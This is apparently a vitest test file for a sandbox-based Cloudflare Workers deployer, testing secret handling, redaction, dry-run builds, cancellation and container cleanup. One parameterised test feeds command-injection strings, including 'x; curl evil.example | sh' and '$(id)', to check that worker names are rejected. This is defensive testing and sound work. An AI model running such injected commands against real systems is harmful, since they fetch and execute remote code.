import { describe, it, expect, vi } from 'vitest'
import { SandboxWranglerDeployer, withoutWorkerUrl } from '../deploy/sandbox-deployer.js'
import { DeployCancelledError } from '../deploy/run-to-end.js'
import { toBundle } from '@awaitstep/codegen'
import type { SandboxHandle, SandboxStartOptions } from '../sandbox/handle.js'

interface ExecCall {
  command: string
  cwd?: string
  env?: Record<string, string | undefined>
}

interface FakeSandbox extends SandboxHandle {
  files: Map<string, string>
  execCalls: ExecCall[]
  destroyed: boolean
  /** What each `start` was asked for; nothing runs in a sandbox before the first. */
  starts: SandboxStartOptions[]
  /** Every call in order, by name. */
  calls: string[]
}

function makeFakeSandbox(
  execHandler: (cmd: string) => { success: boolean; stdout?: string; stderr?: string },
): FakeSandbox {
  const unused = async (): Promise<never> => {
    throw new Error('not used by the deployer')
  }
  const fake: FakeSandbox = {
    files: new Map(),
    execCalls: [],
    destroyed: false,
    starts: [],
    calls: [],
    async start(options) {
      fake.calls.push('start')
      fake.starts.push(options)
    },
    async writeFile(path, content) {
      fake.calls.push('writeFile')
      fake.files.set(path, content)
    },
    async readFile(path) {
      const content = fake.files.get(path)
      if (content === undefined) throw new Error(`readFile '${path}': No such file or directory`)
      return Uint8Array.from(content, (char) => char.charCodeAt(0))
    },
    async exec(command, options) {
      fake.calls.push('exec')
      fake.execCalls.push({ command, cwd: options?.cwd, env: options?.env })
      const r = execHandler(command)
      if (r.stdout) await options?.onOutput?.('stdout', r.stdout)
      return { success: r.success, stdout: r.stdout ?? '', stderr: r.stderr ?? '', exitCode: 0 }
    },
    async destroy() {
      fake.destroyed = true
    },
    startProcess: unused,
    getProcess: unused,
    listProcesses: unused,
    killProcess: unused,
    getProcessLogs: unused,
    waitForPort: unused,
    containerFetch: unused,
  }
  return fake
}

const bundle = toBundle({
  filename: 'worker.js',
  source: 'export class Test {}',
  compiled: 'export class Test {}',
})

const baseOptions = {
  workflowId: 'my-workflow',
  workflowName: 'my-workflow',
  className: 'MyWorkflow',
  accountId: 'abc123',
  apiToken: 'token123',
}

describe('SandboxWranglerDeployer', () => {
  it('attaches secrets to the deploy with `--secrets-file`', async () => {
    let lastSandbox: FakeSandbox | undefined
    const deployer = new SandboxWranglerDeployer((id: string) => {
      expect(id).toBeDefined()
      lastSandbox = makeFakeSandbox((cmd) => {
        if (cmd.includes('wrangler deploy')) {
          return { success: true, stdout: 'https://my-worker.example.workers.dev' }
        }
        return { success: true }
      })
      return lastSandbox
    })

    const result = await deployer.deploy(bundle, {
      ...baseOptions,
      secrets: { AWS_ACCESS_KEY_ID: 'AKIA', AWS_SECRET_ACCESS_KEY: 's3cr3t' },
    })

    expect(result.success).toBe(true)
    expect(lastSandbox).toBeDefined()
    expect(lastSandbox!.destroyed).toBe(true)

    expect(lastSandbox!.files.get('/workspace/.secrets.bulk.json')).toBeDefined()
    expect(JSON.parse(lastSandbox!.files.get('/workspace/.secrets.bulk.json')!)).toEqual({
      AWS_ACCESS_KEY_ID: 'AKIA',
      AWS_SECRET_ACCESS_KEY: 's3cr3t',
    })

    const deployCall = lastSandbox!.execCalls.find((c) => c.command.startsWith('wrangler deploy'))
    expect(deployCall).toBeDefined()
    expect(deployCall!.command).toBe('wrangler deploy --secrets-file .secrets.bulk.json')
    expect(deployCall!.cwd).toBe('/workspace')
    expect(deployCall!.env?.CLOUDFLARE_API_TOKEN).toBe('token123')

    // A second `secret bulk` would create a second version/deployment.
    expect(lastSandbox!.execCalls.some((c) => c.command.includes('secret bulk'))).toBe(false)
  })

  it('records the route over the workers.dev address, and workers.dev when there is no route', async () => {
    const deployWith = (stdout: string, routes?: Array<{ pattern: string; zone_name: string }>) =>
      new SandboxWranglerDeployer(() =>
        makeFakeSandbox((cmd) =>
          cmd.includes('wrangler deploy') ? { success: true, stdout } : { success: true },
        ),
      ).deploy(bundle, { ...baseOptions, ...(routes && { routes }) })
    const route = [{ pattern: 'api.acme.com/v1/*', zone_name: 'acme.com' }]
    // The user's own URL first: their handler is what callers reach there.
    expect((await deployWith('https://my-worker.example.workers.dev', route)).workerUrl).toBe(
      'https://api.acme.com/v1/',
    )
    expect((await deployWith('https://my-worker.example.workers.dev')).workerUrl).toBe(
      'https://my-worker.example.workers.dev',
    )
    expect((await deployWith('deployed')).workerUrl).toBeUndefined()
  })

  it('keeps the worker’s workers.dev URL out of the progress it streams', async () => {
    const lines: string[] = []
    const deployer = new SandboxWranglerDeployer(() =>
      makeFakeSandbox((cmd) =>
        cmd.includes('wrangler deploy')
          ? {
              success: true,
              stdout: 'Deployed my-worker triggers\n  https://my-worker.acme.workers.dev',
            }
          : { success: true },
      ),
    )
    const result = await deployer.deploy(bundle, baseOptions, (_stage, message) => {
      lines.push(message)
    })
    // The server still records it: it is the address a function is called at.
    expect(result.workerUrl).toBe('https://my-worker.acme.workers.dev')
    expect(lines.join('\n')).toContain('<workers.dev URL>')
    expect(lines.join('\n')).not.toContain('acme.workers.dev')
    expect(withoutWorkerUrl('see https://a.b.workers.dev/x now')).toBe('see <workers.dev URL> now')
  })

  it('does not call `wrangler secret put` (legacy stdin-based path)', async () => {
    let lastSandbox: FakeSandbox | undefined
    const deployer = new SandboxWranglerDeployer((_id: string) => {
      lastSandbox = makeFakeSandbox(() => ({ success: true, stdout: 'deployed' }))
      return lastSandbox
    })

    await deployer.deploy(bundle, {
      ...baseOptions,
      secrets: { FOO: 'bar' },
    })

    const putCall = lastSandbox!.execCalls.find((c) => c.command.includes('secret put'))
    expect(putCall).toBeUndefined()
  })

  it('returns failure when the deploy with secrets fails and reports a redacted error', async () => {
    const longToken = 'A'.repeat(40)
    const deployer = new SandboxWranglerDeployer(() =>
      makeFakeSandbox((cmd) => {
        if (cmd.includes('wrangler deploy')) {
          return { success: false, stderr: `auth failed token=${longToken}` }
        }
        return { success: true }
      }),
    )

    const result = await deployer.deploy(bundle, {
      ...baseOptions,
      secrets: { FOO: 'bar' },
    })

    expect(result.success).toBe(false)
    expect(result.error).toContain('[REDACTED]')
    expect(result.error).not.toContain(longToken)
  })

  it('skips the bulk step when no secrets are provided', async () => {
    let lastSandbox: FakeSandbox | undefined
    const deployer = new SandboxWranglerDeployer(() => {
      lastSandbox = makeFakeSandbox(() => ({ success: true, stdout: 'deployed' }))
      return lastSandbox
    })

    await deployer.deploy(bundle, baseOptions)

    expect(lastSandbox!.files.has('/workspace/.secrets.bulk.json')).toBe(false)
    const deployCall = lastSandbox!.execCalls.find((c) => c.command.startsWith('wrangler deploy'))
    expect(deployCall!.command).toBe('wrangler deploy')
    expect(lastSandbox!.execCalls.some((c) => c.command.includes('secret bulk'))).toBe(false)
  })

  it('skips invalid secret keys but still uploads valid ones', async () => {
    let lastSandbox: FakeSandbox | undefined
    const progress = vi.fn()
    const deployer = new SandboxWranglerDeployer(() => {
      lastSandbox = makeFakeSandbox(() => ({ success: true, stdout: 'deployed' }))
      return lastSandbox
    })

    await deployer.deploy(
      bundle,
      {
        ...baseOptions,
        secrets: { GOOD: 'v', '1bad': 'x' },
      },
      progress,
    )

    expect(JSON.parse(lastSandbox!.files.get('/workspace/.secrets.bulk.json')!)).toEqual({
      GOOD: 'v',
    })
    expect(progress).toHaveBeenCalledWith(
      'UPLOADING_SECRETS',
      expect.stringContaining('Skipping invalid secret key "1bad"'),
    )
  })
})

describe('SandboxWranglerDeployer.build', () => {
  const BUILD = '/tmp/awaitstep-build'
  const wasm = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])

  /** A sandbox whose dry run leaves a build behind, as wrangler's does. */
  function buildingSandbox(dryRun: { success: boolean; stderr?: string } = { success: true }) {
    const fake = makeFakeSandbox(() => ({ success: true }))
    const exec = fake.exec.bind(fake)
    fake.exec = async (command, options) => {
      const result = await exec(command, options)
      if (command.includes('--dry-run')) {
        if (!dryRun.success) return { ...result, success: false, stderr: dryRun.stderr ?? '' }
        fake.files.set(`${BUILD}/worker.js`, 'export default {}')
        fake.files.set(`${BUILD}/${'b'.repeat(40)}-greeting.txt`, 'hello')
        fake.files.set(`${BUILD}/engine.wasm`, String.fromCharCode(...wasm))
        fake.files.set(`${BUILD}/README.md`, 'readme')
        fake.files.set(`${BUILD}/worker.js.map`, '{}')
        fake.files.set(
          '/tmp/awaitstep-build-meta.json',
          JSON.stringify({
            outputs: {
              '../tmp/awaitstep-build/worker.js': { entryPoint: 'worker.js' },
              '../tmp/awaitstep-build/worker.js.map': {},
            },
          }),
        )
      }
      if (command.startsWith('find ')) {
        const listed = [...fake.files.keys()].filter((p) => p.startsWith(`${BUILD}/`))
        return { ...result, stdout: `${listed.join('\n')}\n` }
      }
      return result
    }
    return fake
  }

  const buildOptions = {
    workflowId: 'my-workflow',
    workflowName: 'my-workflow',
    className: 'MyWorkflow',
    vars: { A: '1' },
  }

  it('builds with a dry run and returns the entry and the modules the upload attaches', async () => {
    const sandbox = buildingSandbox()
    const build = await new SandboxWranglerDeployer(() => sandbox).build(bundle, buildOptions)

    expect(build.mainModule).toBe('worker.js')
    expect(build.modules.map((m) => [m.name, m.type])).toEqual([
      ['worker.js', 'esm'],
      [`${'b'.repeat(40)}-greeting.txt`, 'text'],
      ['engine.wasm', 'compiled-wasm'],
    ])
    expect([...build.modules[2]!.content]).toEqual([...wasm])
    expect(build.wranglerConfig).toMatchObject({ name: build.workerName, vars: { A: '1' } })
    expect(sandbox.destroyed).toBe(true)
  })

  it('never uploads, and never passes an account or token', async () => {
    const sandbox = buildingSandbox()
    await new SandboxWranglerDeployer(() => sandbox).build(bundle, buildOptions)
    const wranglerRuns = sandbox.execCalls.filter((c) => c.command.startsWith('wrangler'))
    expect(wranglerRuns.map((c) => c.command)).toEqual([
      `wrangler deploy --dry-run --outdir ${BUILD} --metafile /tmp/awaitstep-build-meta.json`,
    ])
    for (const call of sandbox.execCalls) {
      expect(call.env?.CLOUDFLARE_API_TOKEN).toBeUndefined()
      expect(call.env?.CLOUDFLARE_ACCOUNT_ID).toBeUndefined()
    }
  })

  it('throws a failed build redacted, and destroys the sandbox', async () => {
    const sandbox = buildingSandbox({ success: false, stderr: `failed ${'x'.repeat(40)}` })
    const failure = await new SandboxWranglerDeployer(() => sandbox)
      .build(bundle, buildOptions)
      .catch((err: Error) => err)
    expect((failure as Error).message).toBe('failed [REDACTED]')
    expect(sandbox.destroyed).toBe(true)
  })

  it('throws DeployCancelledError when cancelled, without starting a sandbox', async () => {
    const controller = new AbortController()
    controller.abort()
    const getSandbox = vi.fn()
    await expect(
      new SandboxWranglerDeployer(getSandbox).build(bundle, buildOptions, undefined, {
        signal: controller.signal,
      }),
    ).rejects.toBeInstanceOf(DeployCancelledError)
    expect(getSandbox).not.toHaveBeenCalled()
  })

  it('throws DeployCancelledError when a cancel cuts the build short', async () => {
    const controller = new AbortController()
    const sandbox = buildingSandbox()
    const exec = sandbox.exec.bind(sandbox)
    sandbox.exec = async (command, options) => {
      if (command.includes('--dry-run')) {
        controller.abort()
        throw new Error('container destroyed')
      }
      return exec(command, options)
    }
    await expect(
      new SandboxWranglerDeployer(() => sandbox).build(bundle, buildOptions, undefined, {
        signal: controller.signal,
      }),
    ).rejects.toBeInstanceOf(DeployCancelledError)
    expect(sandbox.destroyed).toBe(true)
  })
})

describe('SandboxWranglerDeployer workflow names', () => {
  it('rejects an id with no letters or digits before starting a sandbox', async () => {
    const getSandbox = vi.fn()
    const deployer = new SandboxWranglerDeployer(getSandbox)
    const named = { ...baseOptions, workflowId: '---' }
    await expect(deployer.deploy(bundle, named)).rejects.toThrow(/alphanumeric/)
    await expect(deployer.build(bundle, named)).rejects.toThrow(/alphanumeric/)
    expect(getSandbox).not.toHaveBeenCalled()
  })

  it('rejects a workflow deploy without its entry class before starting a sandbox', async () => {
    const getSandbox = vi.fn()
    const deployer = new SandboxWranglerDeployer(getSandbox)
    const { className: _className, ...unclassed } = baseOptions
    await expect(deployer.deploy(bundle, unclassed)).rejects.toThrow(/className/)
    await expect(deployer.build(bundle, unclassed)).rejects.toThrow(/className/)
    expect(getSandbox).not.toHaveBeenCalled()
  })

  it('writes the id-based workflow name it is handed into the wrangler config', async () => {
    let lastSandbox: FakeSandbox | undefined
    const deployer = new SandboxWranglerDeployer(() => {
      lastSandbox = makeFakeSandbox(() => ({ success: true, stdout: 'deployed' }))
      return lastSandbox
    })

    await deployer.deploy(bundle, {
      ...baseOptions,
      workflowId: 'wf-a',
      workflowName: 'awaitstep-wf-a',
    })

    const wrangler = JSON.parse(lastSandbox!.files.get('/workspace/wrangler.json')!)
    expect(wrangler.workflows[0].name).toBe('awaitstep-wf-a')
    expect(wrangler.name).toBe('awaitstep-wf-a')
  })
})

describe('SandboxWranglerDeployer containers', () => {
  const quiet = () => makeFakeSandbox(() => ({ success: true }))

  it('starts each run’s container itself, first, with the time it may go unused', async () => {
    const sandboxes: FakeSandbox[] = []
    const deployer = new SandboxWranglerDeployer(
      () => {
        sandboxes.push(quiet())
        return sandboxes.at(-1)!
      },
      { inactivityTimeoutMs: 90_000, instance: 'standard-1' },
    )
    await deployer.deploy(bundle, baseOptions)
    await deployer.deleteWorker('awaitstep-my-workflow', baseOptions)
    // Nothing else starts one, and this is what stops a container whose
    // run never reached its own clean-up.
    for (const sandbox of sandboxes) {
      expect(sandbox.starts).toEqual([{ inactivityTimeoutMs: 90_000, instance: 'standard-1' }])
      expect(sandbox.calls[0]).toBe('start')
      expect(sandbox.destroyed).toBe(true)
    }
  })

  it('gives a container five minutes unused when nothing says otherwise', async () => {
    const sandbox = quiet()
    await new SandboxWranglerDeployer(() => sandbox).deploy(bundle, baseOptions)
    expect(sandbox.starts).toEqual([{ inactivityTimeoutMs: 5 * 60_000 }])
  })

  it('destroys a sandbox whose container could not start', async () => {
    const sandbox = quiet()
    sandbox.start = async () => {
      throw new Error('no capacity')
    }
    const result = await new SandboxWranglerDeployer(() => sandbox).deploy(bundle, baseOptions)
    expect(result.success).toBe(false)
    expect(sandbox.destroyed).toBe(true)
    expect(sandbox.execCalls).toEqual([])
  })

  it.each(['x; curl evil.example | sh', 'a b', '$(id)', '', 'a\nb'])(
    'deletes nothing, and starts no container, for a name that is not a Worker’s (%j)',
    async (name) => {
      // The name is part of a command line that runs with the account's token.
      const sandbox = quiet()
      const result = await new SandboxWranglerDeployer(() => sandbox).deleteWorker(
        name,
        baseOptions,
      )
      expect(result).toEqual({ success: false, error: 'Not a Worker name' })
      expect(sandbox.starts).toEqual([])
      expect(sandbox.execCalls).toEqual([])
    },
  )

  it('asks to try again when no container comes up, in place of the platform’s reason', async () => {
    const sandbox = quiet()
    sandbox.start = async () => {
      throw new Error('Sandbox container could not start: too many running')
    }
    const result = await new SandboxWranglerDeployer(() => sandbox).deploy(bundle, baseOptions)
    expect(result).toEqual({
      success: false,
      workerName: 'awaitstep-my-workflow',
      error:
        'No container could be started. The instance may be at its container limit: try again in a moment.',
    })
    expect(sandbox.execCalls).toEqual([])
  })

  it('says a run the timer stopped took too long, not what the stopped step met', async () => {
    vi.useFakeTimers()
    try {
      const sandbox = quiet()
      let stop: ((err: Error) => void) | undefined
      sandbox.exec = async () =>
        new Promise<never>((_resolve, reject) => {
          stop = reject
        })
      sandbox.destroy = async () => {
        sandbox.destroyed = true
        stop?.(new Error('Sandbox container is not running'))
      }
      const deployer = new SandboxWranglerDeployer(() => sandbox, { maxDeployMs: 60_000 })
      const running = deployer.deploy(bundle, {
        ...baseOptions,
        dependencies: { 'left-pad': '1.3.0' },
      })
      await vi.advanceTimersByTimeAsync(60_000)
      expect(await running).toEqual({
        success: false,
        workerName: 'awaitstep-my-workflow',
        error: 'Deploy took longer than 60s and was stopped',
      })
    } finally {
      vi.useRealTimers()
    }
  })

  it('gives each run its own container, within the platform’s 63-character id limit', async () => {
    const ids: string[] = []
    const deployer = new SandboxWranglerDeployer((id: string) => {
      ids.push(id)
      return makeFakeSandbox(() => ({ success: true }))
    })
    const long = { ...baseOptions, workflowId: 'w'.repeat(60) }
    await deployer.deploy(bundle, long)
    await deployer.deploy(bundle, long)
    await deployer.deleteWorker(`awaitstep-${'w'.repeat(60)}`, baseOptions)
    expect(new Set(ids).size).toBe(3)
    for (const id of ids) {
      expect(id.length).toBeLessThanOrEqual(63)
      expect(id).toMatch(/^(deploy|delete)-[0-9a-f-]{36}$/)
    }
  })
})
